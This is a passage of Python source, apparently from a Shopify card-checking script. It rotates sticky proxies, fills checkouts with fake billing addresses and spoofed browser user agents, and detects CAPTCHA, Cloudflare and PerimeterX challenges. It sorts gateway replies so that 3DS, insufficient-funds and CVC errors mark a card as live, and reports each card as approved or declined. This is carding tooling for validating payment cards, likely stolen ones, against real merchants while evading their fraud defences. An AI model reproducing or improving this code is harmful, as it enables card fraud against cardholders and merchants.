                self._fail_streak = 0


# ============================================================
# Site Semaphore Manager
# ============================================================
class SiteSemaphoreManager:
    def __init__(self):
        self._semaphores = {}
        self._refs = {}
        self._lock = asyncio.Lock()

    async def acquire(self, domain):
        async with self._lock:
            if domain not in self._semaphores:
                self._semaphores[domain] = AdaptiveSemaphore(
                    initial=_cfg("MAX_PER_SITE_INITIAL", 10),
                    min_v=_cfg("MAX_PER_SITE_MIN", 3),
                    max_v=_cfg("MAX_PER_SITE_MAX", 25),
                    success_thresh=_cfg("ADAPTIVE_SUCCESS_STREAK", 10),
                    fail_thresh=_cfg("ADAPTIVE_FAIL_STREAK", 5),
                )
                self._refs[domain] = 0
            self._refs[domain] += 1
            return self._semaphores[domain]

    async def release(self, domain):
        async with self._lock:
            if domain not in self._refs:
                return
            self._refs[domain] -= 1
            if self._refs[domain] <= 0:
                self._semaphores.pop(domain, None)
                self._refs.pop(domain, None)


# ============================================================
# Proxy Manager
# ============================================================
class ProxyManager:
    def __init__(self):
        self._stats = {}
        self._sticky = {}
        self._sticky_ts = {}
        self._lock = asyncio.Lock()
        self._fallback_cache = {"loaded_at": 0.0, "list": []}

    def parse(self, s):
        if not s:
            return None
        s = s.replace(" ", "").strip()
        if s.lower().startswith(('http://', 'https://', 'socks5://', 'socks5h://',
                                  'socks4://', 'socks4a://', 'socks://')):
            return s
        if '@' in s:
            return f"http://{s}"
        parts = s.split(':')
        if len(parts) == 2:
            return f"http://{parts[0]}:{parts[1]}"
        if len(parts) == 4:
            return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
        return f"http://{s}"

    def _load_fallback(self):
        now = time.time()
        if now - self._fallback_cache["loaded_at"] < 60 and self._fallback_cache["list"]:
            return self._fallback_cache["list"]
        data_dir = _CFG.get('DATA_DIR') or os.path.dirname(os.path.abspath(globals().get('__file__') or 'main_jemny-up-v22.py'))
        files = [
            os.path.join(data_dir, 'proxies.txt'),
            os.path.join(data_dir, 'st_proxies.txt'),
            os.path.join(data_dir, 'gw_proxies.txt'),
        ]
        all_p = []
        for f in files:
            if os.path.exists(f):
                try:
                    with open(f, 'r', encoding='utf-8') as fh:
                        for line in fh:
                            line = line.strip()
                            if line and not line.startswith('#'):
                                p = self.parse(line)
                                if p and "example.com" not in p:
                                    all_p.append(p)
                except Exception:
                    pass
        self._fallback_cache["loaded_at"] = now
        self._fallback_cache["list"] = all_p
        return all_p

    def _score(self, proxy):
        s = self._stats.get(proxy, {"success": 0, "fail": 0})
        total = s.get("success", 0) + s.get("fail", 0)
        return 0.5 if total == 0 else s.get("success", 0) / total

    async def get_or_assign(self, checkout_id, current_proxy):
        if not checkout_id:
            return current_proxy
        async with self._lock:
            if checkout_id in self._sticky:
                return self._sticky[checkout_id]
            if current_proxy:
                parsed_current = self.parse(current_proxy)
                if parsed_current:
                    self._sticky[checkout_id] = parsed_current
                    self._sticky_ts[checkout_id] = time.time()
                    return parsed_current
            candidates = self._load_fallback()
            if not candidates:
                return None
            clean = [p for p in candidates if self._score(p) >= 0.2]
            if not clean:
                clean = candidates
            clean.sort(key=self._score, reverse=True)
            top = clean[:max(1, len(clean) // 3)]
            chosen = random.choice(top) if top else None
            if chosen:
                self._sticky[checkout_id] = chosen
                self._sticky_ts[checkout_id] = time.time()
            return chosen

    async def record_success(self, proxy):
        if not proxy:
            return
        async with self._lock:
            s = self._stats.setdefault(proxy, {"success": 0, "fail": 0, "last_fail": 0.0})
            s["success"] += 1

    async def record_fail(self, proxy):
        if not proxy:
            return
        async with self._lock:
            s = self._stats.setdefault(proxy, {"success": 0, "fail": 0, "last_fail": 0.0})
            s["fail"] += 1
            s["last_fail"] = time.time()

    async def release(self, checkout_id):
        if not checkout_id:
            return
        async with self._lock:
            self._sticky.pop(checkout_id, None)
            self._sticky_ts.pop(checkout_id, None)

    async def cleanup_stale(self, max_age=300):
        now = time.time()
        async with self._lock:
            stale = [k for k, ts in self._sticky_ts.items() if now - ts > max_age]
            for k in stale:
                self._sticky.pop(k, None)
                self._sticky_ts.pop(k, None)
            if len(self._sticky_ts) > 5000:
                sorted_ts = sorted(self._sticky_ts.items(), key=lambda x: x[1])
                to_remove = len(self._sticky_ts) - 2500
                for k, _ in sorted_ts[:to_remove]:
                    self._sticky.pop(k, None)
                    self._sticky_ts.pop(k, None)


# ============================================================
# Global + User Semaphores
# ============================================================
_global_semaphore = None
_global_semaphore_lock = asyncio.Lock()
_user_semaphores = {}
_user_semaphore_lock = asyncio.Lock()


async def _get_global_semaphore():
    global _global_semaphore
    if _global_semaphore is None:
        async with _global_semaphore_lock:
            if _global_semaphore is None:
                _global_semaphore = asyncio.Semaphore(_cfg("MAX_CONCURRENT", _CFG["MAX_CONCURRENT"]))
    return _global_semaphore


async def _get_user_semaphore(uid):
    if uid:
        safe_uid = hashlib.sha256(str(uid).encode()).hexdigest()[:16]
    else:
        safe_uid = "anonymous"
    async with _user_semaphore_lock:
        if safe_uid not in _user_semaphores:
            _user_semaphores[safe_uid] = asyncio.Semaphore(_cfg("MAX_PER_USER", 100))
        return _user_semaphores[safe_uid]


# ============================================================
# Singletons
# ============================================================
_proxy_cb = ProxyCircuitBreaker()
_site_cb = SiteCircuitBreaker()
_site_sem_mgr = SiteSemaphoreManager()
_proxy_manager = ProxyManager()


# ============================================================
# C2C (currency → country)
# ============================================================
C2C = {
    "USD": "US", "CAD": "CA", "INR": "IN", "AED": "AE",
    "HKD": "HK", "GBP": "GB", "CHF": "CH", "AUD": "AU",
    "EUR": "DE", "JPY": "JP", "SGD": "SG", "CNY": "CN",
    "NZD": "NZ", "MXN": "MX", "SEK": "SE", "NOK": "NO", "DKK": "DK",
}


# ============================================================
# Address Book
# ============================================================
book = {
    "US": [
        {"address1": "350 Fifth Ave", "city": "New York", "postalCode": "10118", "zoneCode": "NY", "countryCode": "US", "phone": "2125550100"},
        {"address1": "233 S Wacker Dr", "city": "Chicago", "postalCode": "60606", "zoneCode": "IL", "countryCode": "US", "phone": "3125550147"},
        {"address1": "1 Apple Park Way", "city": "Cupertino", "postalCode": "95014", "zoneCode": "CA", "countryCode": "US", "phone": "4085550100"},
        {"address1": "888 Brickell Ave", "city": "Miami", "postalCode": "33131", "zoneCode": "FL", "countryCode": "US", "phone": "3055550189"},
        {"address1": "100 Main St", "city": "Houston", "postalCode": "77002", "zoneCode": "TX", "countryCode": "US", "phone": "7135550142"},
    ],
    "CA": [
        {"address1": "88 Queen St W", "city": "Toronto", "postalCode": "M5H 2M4", "zoneCode": "ON", "countryCode": "CA", "phone": "4165550198"},
        {"address1": "1055 W Georgia St", "city": "Vancouver", "postalCode": "V6E 3P3", "zoneCode": "BC", "countryCode": "CA", "phone": "6045550100"},
        {"address1": "1000 De La Commune", "city": "Montreal", "postalCode": "H2L 1X3", "zoneCode": "QC", "countryCode": "CA", "phone": "5145550145"},
    ],
    "GB": [
        {"address1": "221B Baker St", "city": "London", "postalCode": "NW1 6XE", "zoneCode": "ENG", "countryCode": "GB", "phone": "2079460123"},
        {"address1": "1 Piccadilly", "city": "London", "postalCode": "W1J 0DA", "zoneCode": "ENG", "countryCode": "GB", "phone": "2074990234"},
        {"address1": "30 St Mary Axe", "city": "London", "postalCode": "EC3A 8BF", "zoneCode": "ENG", "countryCode": "GB", "phone": "2070717234"},
    ],
    "AU": [
        {"address1": "1 Martin Place", "city": "Sydney", "postalCode": "2000", "zoneCode": "NSW", "countryCode": "AU", "phone": "291234567"},
        {"address1": "120 Collins St", "city": "Melbourne", "postalCode": "3000", "zoneCode": "VIC", "countryCode": "AU", "phone": "396541234"},
        {"address1": "45 Eagle St", "city": "Brisbane", "postalCode": "4000", "zoneCode": "QLD", "countryCode": "AU", "phone": "732210000"},
    ],
    "IN": [
        {"address1": "221B MG Road", "city": "Mumbai", "postalCode": "400001", "zoneCode": "MH", "countryCode": "IN", "phone": "2222625757"},
        {"address1": "15 Brigade Road", "city": "Bangalore", "postalCode": "560001", "zoneCode": "KA", "countryCode": "IN", "phone": "8022221000"},
        {"address1": "10 Connaught Place", "city": "New Delhi", "postalCode": "110001", "zoneCode": "DL", "countryCode": "IN", "phone": "1123341234"},
    ],
    "AE": [
        {"address1": "Burj Khalifa Tower", "city": "Dubai", "postalCode": "00000", "zoneCode": "DU", "countryCode": "AE", "phone": "97143231234"},
        {"address1": "Al Maryah Island", "city": "Abu Dhabi", "postalCode": "00000", "zoneCode": "AZ", "countryCode": "AE", "phone": "97126969696"},
    ],
    "HK": [
        {"address1": "88 Queensway", "city": "Admiralty", "postalCode": "999077", "zoneCode": "HK", "countryCode": "HK", "phone": "85228689111"},
        {"address1": "Nathan Road 100", "city": "Kowloon", "postalCode": "999077", "zoneCode": "KL", "countryCode": "HK", "phone": "85227216688"},
    ],
    "CN": [
        {"address1": "8 Zhongguancun St", "city": "Beijing", "postalCode": "100080", "zoneCode": "11", "countryCode": "CN", "phone": "1062512345"},
        {"address1": "100 Century Ave", "city": "Shanghai", "postalCode": "200120", "zoneCode": "31", "countryCode": "CN", "phone": "2150504000"},
    ],
    "CH": [
        {"address1": "Gotthardstrasse 17", "city": "Zurich", "postalCode": "8002", "zoneCode": "ZH", "countryCode": "CH", "phone": "442012000"},
        {"address1": "Rue du Rhone 48", "city": "Geneva", "postalCode": "1204", "zoneCode": "GE", "countryCode": "CH", "phone": "227083300"},
    ],
    "DE": [
        {"address1": "Unter den Linden 77", "city": "Berlin", "postalCode": "10117", "zoneCode": "BE", "countryCode": "DE", "phone": "3020450"},
        {"address1": "Maximilianstr 5", "city": "Munich", "postalCode": "80539", "zoneCode": "BY", "countryCode": "DE", "phone": "8921230"},
        {"address1": "Kaiserstr 10", "city": "Frankfurt", "postalCode": "60311", "zoneCode": "HE", "countryCode": "DE", "phone": "6921230"},
    ],
    "FR": [
        {"address1": "1 Ave des Champs-Elysees", "city": "Paris", "postalCode": "75008", "zoneCode": "IDF", "countryCode": "FR", "phone": "140695000"},
        {"address1": "20 Rue de la Paix", "city": "Paris", "postalCode": "75002", "zoneCode": "IDF", "countryCode": "FR", "phone": "142333333"},
    ],
    "NL": [
        {"address1": "Dam 1", "city": "Amsterdam", "postalCode": "1012 JS", "zoneCode": "NH", "countryCode": "NL", "phone": "2055000200"},
        {"address1": "Binnenhof 1A", "city": "The Hague", "postalCode": "2513 AA", "zoneCode": "ZH", "countryCode": "NL", "phone": "703564434"},
    ],
    "SG": [
        {"address1": "1 Raffles Place", "city": "Singapore", "postalCode": "048616", "zoneCode": "SG", "countryCode": "SG", "phone": "65350001"},
        {"address1": "8 Marina View", "city": "Singapore", "postalCode": "018960", "zoneCode": "SG", "countryCode": "SG", "phone": "65350002"},
    ],
    "JP": [
        {"address1": "2-1 Marunouchi", "city": "Tokyo", "postalCode": "100-0005", "zoneCode": "13", "countryCode": "JP", "phone": "332138888"},
        {"address1": "1-chome Namba", "city": "Osaka", "postalCode": "542-0076", "zoneCode": "27", "countryCode": "JP", "phone": "662414101"},
    ],
    "MX": [
        {"address1": "Paseo de la Reforma 505", "city": "Mexico City", "postalCode": "06600", "zoneCode": "CMX", "countryCode": "MX", "phone": "5555550100"},
        {"address1": "Av Constitucion 1065", "city": "Monterrey", "postalCode": "64000", "zoneCode": "NLE", "countryCode": "MX", "phone": "8183330100"},
    ],
    "SE": [
        {"address1": "Drottninggatan 53", "city": "Stockholm", "postalCode": "111 21", "zoneCode": "AB", "countryCode": "SE", "phone": "86790000"},
    ],
    "NO": [
        {"address1": "Karl Johans Gate 22", "city": "Oslo", "postalCode": "0026", "zoneCode": "03", "countryCode": "NO", "phone": "22341000"},
    ],
    "DK": [
        {"address1": "Stroget 5", "city": "Copenhagen", "postalCode": "1001", "zoneCode": "84", "countryCode": "DK", "phone": "33150000"},
    ],
    "NZ": [
        {"address1": "1 Queen St", "city": "Auckland", "postalCode": "1010", "zoneCode": "AUK", "countryCode": "NZ", "phone": "93090000"},
        {"address1": "148 Lambton Quay", "city": "Wellington", "postalCode": "6011", "zoneCode": "WGN", "countryCode": "NZ", "phone": "44990000"},
    ],
    "DEFAULT": [
        {"address1": "350 Fifth Ave", "city": "New York", "postalCode": "10118", "zoneCode": "NY", "countryCode": "US", "phone": "2125550100"},
        {"address1": "233 S Wacker Dr", "city": "Chicago", "postalCode": "60606", "zoneCode": "IL", "countryCode": "US", "phone": "3125550147"},
    ],
}


# ============================================================
# Keywords
# ============================================================
_OTP_REGEX = re.compile(r"(?<![A-Z0-9])OTP")


_APPROVED_KEYWORDS = (
    "3DS_AUTHENTICATION", "3DS_AUTH", "3DS",
    "AUTHENTICATION_REQUIRED", "ACTIONREQUIRED", "ACTION_REQUIRED",
    "INSUFFICIENT_FUNDS", "INSUFFICIENT FUNDS", "NOT SUFFICIENT FUNDS",
    "INCORRECT_CVC", "INVALID_CVC", "SECURITY_CODE",
    "CVV", "CVC_MISMATCH",
    "INCORRECT_ZIP", "INCORRECT ZIP",
    "OTP_REQUIRED",
    "INCORRECT_NUMBER", "INVALID_NUMBER",
)

_DECLINED_KEYWORDS = (
    "CARD_DECLINED", "DECLINED", "DO_NOT_HONOR", "GENERIC_ERROR",
    "EXPIRED_CARD", "PICKUP_CARD",
    "LOST_CARD", "STOLEN_CARD", "FRAUD", "CALL_ISSUER",
    "TRANSACTION_NOT_ALLOWED", "PROCESSING_ERROR",
    "PAYMENT_METHOD_NOT_AVAILABLE", "AUTHENTICATION_FAILED",
    "INVALID_CC", "INVALID_CARD",
    "PAYMENT_FAILED",
)

_INFRA_ERROR_KEYWORDS = (
    "STEP ", "FAILED:", "RETURNED 4", "RETURNED 5", "RETURNED 402",
    "RETURNED 422", "RETURNED 429", "CURL:", "CONNECT TUNNEL",
    "COULD NOT EXTRACT", "COULD NOT", "POLL ", "EXCEEDED 30",
    "PROXY", "TIMEOUT", "TIMED OUT", "INVENTORYRESERVATIONFAILURE",
    "NO SHOPIFY", "LIBCURL",
    'receipt id is empty', 'handle is empty', 'product id is empty',
    'tax amount is empty', 'payment method identifier is empty',
    'invalid url', 'error in 1st req', 'error in 1 req',
    'cloudflare', 'connection failed', 'timed out',
    'access denied', 'tlsv1 alert', 'ssl routines',
    'could not resolve', 'domain name not found',
    'name or service not known', 'openssl ssl_connect',
    'empty reply from server', 'httperror504', 'http error',
    '502', '503', '504', 'bad gateway', 'service unavailable',
    'gateway timeout', 'network error', 'connection reset',
    'failed to detect product', 'failed to create checkout',
    'failed to tokenize card', 'failed to get proposal data',
    'submit rejected:', 'handle error', 'http 404',
    'delivery_delivery_line_detail_changed', 'delivery_address2_required',
    'url rejected', 'malformed input', 'amount_too_small',
    'site dead', 'captcha_required', 'captcha required', 'site errors',
    'no_session_token', 'tokenize_fail',
    'cart failed with status', 'checkout failed:',
    'graphql error: invalid json',
    'negotiation failed', 'checkpoint denied',
    'throttled - retry', 'rate_limited_429',
    'session_token_expired', 'session_creation_failed',
    'invalid_session', 'session_error',
)

_INFRA_ERROR_UPPER = tuple(k.upper() for k in _INFRA_ERROR_KEYWORDS)


def _is_approved_keyword(msg_upper: str) -> bool:
    if any(k in msg_upper for k in _APPROVED_KEYWORDS):
        return True
    return _OTP_REGEX.search(msg_upper) is not None


# ============================================================
# UA Profiles (Chrome 136 only)
# ============================================================
_UA_PROFILES = [
    ('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36',
     '"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="99"', '?0', '"macOS"'),
    ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36',
     '"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="99"', '?0', '"Windows"'),
    ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
     '"Chromium";v="131", "Not_A Brand";v="8", "Google Chrome";v="131"', '?0', '"Windows"'),
    ('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
     '"Chromium";v="131", "Not_A Brand";v="8", "Google Chrome";v="131"', '?0', '"macOS"'),
]


def pick_ua_profile():
    return random.choice(_UA_PROFILES)


def pick_addr(url, cc=None, rc=None):
    cc = (cc or "").upper()
    rc = (rc or "").upper()
    dom = urlparse(url).netloc
    tcn = dom.split('.')[-1].upper()

    def _pick(entries):
        return random.choice(entries) if isinstance(entries, list) else entries

    if tcn in book:
        return _pick(book[tcn])

    ccn = C2C.get(cc)
    if rc in book and ccn == rc:
        return _pick(book[rc])
    elif rc in book:
        return _pick(book[rc])
    return _pick(book["DEFAULT"])


# ============================================================
# Safe Extractors
# ============================================================
def _get_status(resp) -> int:
    if resp is None:
        return 0
    s = getattr(resp, "status_code", None)
    if s is None:
        s = getattr(resp, "status", None)
    try:
        return int(s) if s is not None else 0
    except (TypeError, ValueError):
        return 0


def _get_text(resp) -> str:
    if resp is None:
        return ""
    t = getattr(resp, "text", "")
    if t is None:
        return ""
    if isinstance(t, str):
        return t
    if isinstance(t, bytes):
        try:
            return t.decode("utf-8", errors="ignore")
        except Exception:
            return ""
    return str(t)


def extract_between(text, start, end):
    if not text or not start or not end:
        return None
    try:
        if start in text:
            parts = text.split(start, 1)
            if len(parts) > 1:
                if end in parts[1]:
                    result = parts[1].split(end, 1)[0]
                    return result if result else None
        return None
    except Exception:
        return None


def _extract_checkout_config_field(text, field_name):
    if not text:
        return None
    try:
        m = re.search(
            r'<script[^>]*id=["\']checkout-configuration["\'][^>]*>(.*?)</script>',
            text, re.DOTALL
        )
        if m:
            block = m.group(1)
            fm = re.search(
                r'"' + re.escape(field_name) + r'"\s*:\s*"([^"]{4,})"',
                block
            )
            if fm:
                return fm.group(1)
        fm = re.search(
            r'"' + re.escape(field_name) + r'"\s*:\s*"([^"]{4,})"',
            text
        )
        return fm.group(1) if fm else None
    except Exception:
        return None


def _extract_build_id(response, html_text: str) -> Optional[str]:
    """يستخرج build_id من الهيدر أو HTML أو JS URL — مصادر متعددة."""
    try:
        if response is not None and response.headers:
            for k, v in response.headers.items():
                if k.lower() == "x-checkout-web-build-id":
                    m = re.search(r"[a-f0-9]{20,}", str(v))
                    if m:
                        return m.group(0)
    except Exception:
        pass
    if not html_text:
        return None
    m = re.search(r'"commitSha"\s*:\s*"([a-f0-9]{40})"', html_text)
    if m:
        return m.group(1)
    for pat in (
        r'"buildId"\s*:\s*"([a-f0-9]{20,})"',
        r'"build_id"\s*:\s*"([a-f0-9]{20,})"',
        r'"webBuildId"\s*:\s*"([a-f0-9]{20,})"',
    ):
        m = re.search(pat, html_text)
        if m:
            return m.group(1)
    m = re.search(r'/checkout-web/([a-f0-9]{20,})/', html_text)
    if m:
        return m.group(1)
    return None


def _extract_payment_terms_id(body: str) -> str:
    """يستخرج sellerProposal.paymentFlexibilityPaymentTermsTemplate.id بأمان."""
    if not body:
        return ""
    try:
        d = json.loads(body)
        seller = (
            ((d.get("data") or {}).get("session") or {})
            .get("negotiate", {}).get("result", {})
            .get("sellerProposal") or {}
        )
        pt = seller.get("paymentFlexibilityPaymentTermsTemplate")
        if isinstance(pt, dict):
            return pt.get("id") or ""
    except Exception:
        pass
    m = re.search(
        r'"paymentFlexibilityPaymentTermsTemplate"\s*:\s*\{[^}]*?"id"\s*:\s*"([^"]+)"',
        body,
    )
    return m.group(1) if m else ""

def _ensure_first_payment_line(vars_dict: dict) -> dict:
    """يضمن وجود عنصر أول في paymentLines بأمان دون كسر البنية الحالية."""
    payment_obj = vars_dict.setdefault("input", {}).setdefault("payment", {})
    lines_list = payment_obj.get("paymentLines")
    if not isinstance(lines_list, list) or len(lines_list) == 0:
        payment_obj["paymentLines"] = [{}]
        lines_list = payment_obj["paymentLines"]
    if not isinstance(lines_list[0], dict):
        lines_list[0] = {}
    return lines_list[0]


# ============================================================
# Classification
# ============================================================
def extract_clean_response(message):
    if not message:
        return "UNKNOWN_ERROR"
    msg = str(message)
    msg_upper = msg.upper()

    if any(k in msg_upper for k in ("ORDER_PLACED", "SUCCESSFULRECEIPT", "PROCESSEDRECEIPT")):
        return "ORDER_PLACED"

    _hard_decline = (
        "CARD_DECLINED", "DO_NOT_HONOR", "LOST_CARD", "STOLEN_CARD",
        "FRAUD", "PICKUP_CARD", "CALL_ISSUER",
        "PAYMENT_METHOD_NOT_AVAILABLE", "AUTHENTICATION_FAILED",
        "INVALID_CC", "INVALID_CARD", "CARD_EXPIRED", "EXPIRED_CARD",
        "TRANSACTION_NOT_ALLOWED", "RESTRICTED_CARD",
    )
    if any(k in msg_upper for k in _hard_decline):
        return "CARD_DECLINED"

    if any(k in msg_upper for k in ("3DS_AUTHENTICATION", "3DS_AUTH", "3DS_REQUIRED")):
        return "3DS_AUTHENTICATION"
    if "OTP_REQUIRED" in msg_upper or _OTP_REGEX.search(msg_upper):
        return "OTP_REQUIRED"
    if "ACTION_REQUIRED" in msg_upper or "ACTIONREQUIRED" in msg_upper:
        return "ACTION_REQUIRED"
    if "AUTHENTICATION_REQUIRED" in msg_upper:
        return "AUTHENTICATION_REQUIRED"

    if any(k in msg_upper for k in (
        "INSUFFICIENT_FUNDS", "INSUFFICIENT FUNDS", "NOT SUFFICIENT FUNDS",
        "EXCEEDS_BALANCE", "INSUFFICIENT_BALANCE",
    )):
        return "INSUFFICIENT_FUNDS"

    if any(k in msg_upper for k in ("INCORRECT_NUMBER", "INVALID_NUMBER")):
        return "INCORRECT_NUMBER"
    if any(k in msg_upper for k in ("INCORRECT_CVC", "INVALID_CVC", "SECURITY_CODE", "CVC_MISMATCH")):
        return "INCORRECT_CVC"
    if any(k in msg_upper for k in ("INCORRECT_ZIP", "INCORRECT ZIP")):
        return "INCORRECT_ZIP"

    _prefixes = ("Site error: ", "Site errors: ", "Error: ", "ERROR: ")
    for _pfx in _prefixes:
        if message.startswith(_pfx):
            message = message[len(_pfx):]
            break

    _KNOWN = {
        "RATE_LIMITED_429", "PRICE_TOO_HIGH", "CAPTCHA_REQUIRED",
        "ORDER_PLACED", "CARD_DECLINED", "TIMEOUT", "OTP_REQUIRED",
        "ORDER_TOTAL_CHANGED", "MISMATCHED_BILL", "PROXY_ERROR",
        "ACTION_REQUIRED", "3DS_REQUIRED", "AUTHENTICATION_REQUIRED",
        "INSUFFICIENT_FUNDS", "INSUFFICIENT_BALANCE", "DECLINED",
        "PAYMENT_FAILED", "CARD_EXPIRED", "INVALID_CC",
        "3DS_AUTHENTICATION", "INCORRECT_NUMBER",
    }
    if message.strip() in _KNOWN:
        return message.strip()

    patterns = [
        r'(PAYMENTS_[A-Z0-9_]+)', r'(CARD_[A-Z0-9_]+)',
        r'([A-Z]+_[A-Z0-9]+_[A-Z0-9_]+)', r'([A-Z]+_[A-Z0-9_]+)',
        r'code["\']?\s*[:=]\s*["\']?([^"\',\s]+)["\']?',
        r'{"code":"([^"]+)"', r"'code':'([^']+)'"
    ]
    for pattern in patterns:
        matches = re.findall(pattern, message, re.IGNORECASE)
        for match in matches:
            if isinstance(match, tuple):
                match = match[0]
            if match and "_" in match and len(match) < 60:
                match_upper = match.upper()
                if "3DS" in match_upper:
                    return "3DS_AUTHENTICATION"
                if _OTP_REGEX.search(match_upper):
                    return "OTP_REQUIRED"
                if "INSUFFICIENT" in match_upper or "BALANCE" in match_upper:
                    return "INSUFFICIENT_FUNDS"
                if "INCORRECT_NUMBER" in match_upper or "INVALID_NUMBER" in match_upper:
                    return "INCORRECT_NUMBER"
                if "ACTION" in match_upper and "REQUIRED" in match_upper:
                    return "ACTION_REQUIRED"
                return match_upper

    words = message.split()
    if words:
        first_word = words[0]
        if "_" in first_word and first_word.replace("_", "").isalnum():
            first_upper = first_word.upper()
            if "3DS" in first_upper:
                return "3DS_AUTHENTICATION"
            if _OTP_REGEX.search(first_upper):
                return "OTP_REQUIRED"
            if "INCORRECT_NUMBER" in first_upper or "INVALID_NUMBER" in first_upper:
                return "INCORRECT_NUMBER"
            return first_upper

    if "invalid json" in message.lower():
        return "INVALID_JSON_RESPONSE"
    if "not a shopify" in message.lower():
        return "NOT_SHOPIFY_SITE"
    if "no products" in message.lower():
        return "NO_PRODUCTS_FOUND"
    if "timed out" in message.lower() or "timeout" in message.lower():
        return "TIMEOUT"
    if "rate limit" in message.lower() or "429" in message:
        return "RATE_LIMITED_429"
    if "captcha" in message.lower():
        return "CAPTCHA_REQUIRED"

    return message[:200]


# ============================================================
# Response Builder
# ============================================================
def _response_price(price):
    try:
        return float(str(price).replace(',', '').strip())
    except (TypeError, ValueError):
        return 0.0


def _build_response_data(success, message, gateway, price, currency, card, elapsed, proxy_status="Live"):
    response_code = extract_clean_response(message)
    msg_upper = str(message).upper()

    is_charged = any(k in msg_upper for k in ("ORDER_PLACED", "SUCCESSFULRECEIPT", "PROCESSEDRECEIPT"))
    is_declined = any(k in msg_upper for k in _DECLINED_KEYWORDS)
    is_approved = _is_approved_keyword(msg_upper) and not is_declined
    is_error = any(k in msg_upper for k in _INFRA_ERROR_UPPER)

    actual_success = success
    if is_charged or is_approved:
        actual_success = True
    elif is_declined or is_error:
        actual_success = False

    status_str = "true" if actual_success else "false"

    if is_charged:
        response = "ORDER_PLACED"
    elif is_approved:
        if "OTP_REQUIRED" in msg_upper or _OTP_REGEX.search(msg_upper):
            response = "OTP_REQUIRED"
        elif any(k in msg_upper for k in ("3DS_AUTHENTICATION", "3DS_AUTH", "3DS_REQUIRED")):
            response = "3DS_AUTHENTICATION"
        elif "ACTION_REQUIRED" in msg_upper or "ACTIONREQUIRED" in msg_upper:
            response = "ACTION_REQUIRED"
        elif "AUTHENTICATION_REQUIRED" in msg_upper:
            response = "AUTHENTICATION_REQUIRED"
        elif any(k in msg_upper for k in ("INSUFFICIENT_FUNDS", "BALANCE")):
            response = "INSUFFICIENT_FUNDS"
        elif any(k in msg_upper for k in ("INCORRECT_NUMBER", "INVALID_NUMBER")):
            response = "INCORRECT_NUMBER"
        elif any(k in msg_upper for k in ("INCORRECT_CVC", "INVALID_CVC", "CVV", "SECURITY_CODE")):
            response = "INCORRECT_CVC"
        elif any(k in msg_upper for k in ("INCORRECT_ZIP", "INCORRECT ZIP")):
            response = "INCORRECT_ZIP"
        else:
            response = response_code or "APPROVED"
    elif is_declined:
        response = response_code or "CARD_DECLINED"
    elif is_error:
        response = response_code or "SITE_ERROR"
    else:
        response = response_code or "UNKNOWN"

    gateway_name = gateway or "Shopify Payments"
    price_value = str(_response_price(price)) if price else "0.0"
    proxy_status_value = proxy_status if proxy_status else "Live"

    return {
        "Gateway": gateway_name,
        "Price": price_value,
        "Proxy": proxy_status_value,
        "Response": response,
        "Status": status_str,
        "CC": card,
    }


# ============================================================
# Proxy Helpers
# ============================================================
def _build_proxy_url(proxy_str):
    if not proxy_str or not isinstance(proxy_str, str):
        return None
    s = proxy_str.strip()
    if s.startswith(("http://", "https://", "socks5://", "socks5h://", "socks4://", "socks4a://")):
        return s
    if '@' in s:
        return f"http://{s}"
    parts = s.split(':')
    if len(parts) == 2:
        return f"http://{parts[0]}:{parts[1]}"
    elif len(parts) == 4:
        return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    elif len(parts) == 3:
        return f"http://{parts[2]}@{parts[0]}:{parts[1]}"
    return None


def detect_challenge_reason(response_text: str) -> Optional[str]:
    if not response_text or not isinstance(response_text, str):
        return None
    low = response_text.lower()
    if any(k in low for k in (
        '"code":"captcha_required"',
        "'code':'captcha_required'",
        '"message":"captcha_required"',
        'captcha_required',
        'captcha required',
        'captcha challenge',
    )):
        return "SHOPIFY_CAPTCHA_REQUIRED"
    if any(k in low for k in (
        'cf-mitigation', 'challenge-platform', 'cdn-cgi/challenge-platform',
        'cf-browser-verification', 'jschl-vc', 'cf_chl_opt',
    )):
        return "CLOUDFLARE_CHALLENGE"
    if 'px-captcha' in low or '_pxhd' in low or 'perimeterx' in low:
        return "PERIMETERX_CHALLENGE"
    if any(k in low for k in ('ddos-guard', 'ddg-captcha', 'incapsula', 'visid_incap', 'akamai bot', 'sec-cpt-')):
        return "WAF_CHALLENGE"
    if 'h-captcha' in low or re.search(r'(?:hcaptcha|turnstile|recaptcha)[\s_-]?(?:challenge|widget|sitekey|token|iframe)', response_text, re.IGNORECASE):
        return "WIDGET_CHALLENGE"
    if 'security check' in low and ('cloudflare' in low or 'captcha' in low or 'challenge' in low):
        return "WAF_CHALLENGE"
    return None


def is_captcha_required(response_text):
    return detect_challenge_reason(response_text) is not None


# ============================================================
# Products Cache
# ============================================================
_products_cache: Dict[str, Dict[str, Any]] = {}
_PRODUCTS_CACHE_LOCK = asyncio.Lock()


async def _get_cached_products(domain: str) -> Optional[List[Dict[str, Any]]]:
    async with _PRODUCTS_CACHE_LOCK:
        entry = _products_cache.get(domain)
        if entry and time.time() - entry["ts"] < _cfg("PRODUCTS_CACHE_TTL", 120):
            return entry["data"]
        return None


async def _set_cached_products(domain: str, products: List[Dict[str, Any]]) -> None:
    async with _PRODUCTS_CACHE_LOCK:
        _products_cache[domain] = {"data": products, "ts": time.time()}
        max_size = _cfg("PRODUCTS_CACHE_MAX", 500)
        if len(_products_cache) <= max_size:
            return
        now = time.time()
        ttl = _cfg("PRODUCTS_CACHE_TTL", 120)
        stale = [k for k, v in _products_cache.items() if now - v["ts"] > ttl]
        for k in stale:
            _products_cache.pop(k, None)
        if len(_products_cache) > max_size:
            ratio = _cfg("PRODUCTS_CACHE_KEEP_RATIO", 0.8)
            keep = int(max_size * ratio)
            sorted_items = sorted(_products_cache.items(), key=lambda x: x[1].get("ts", 0))
            to_remove = len(_products_cache) - keep
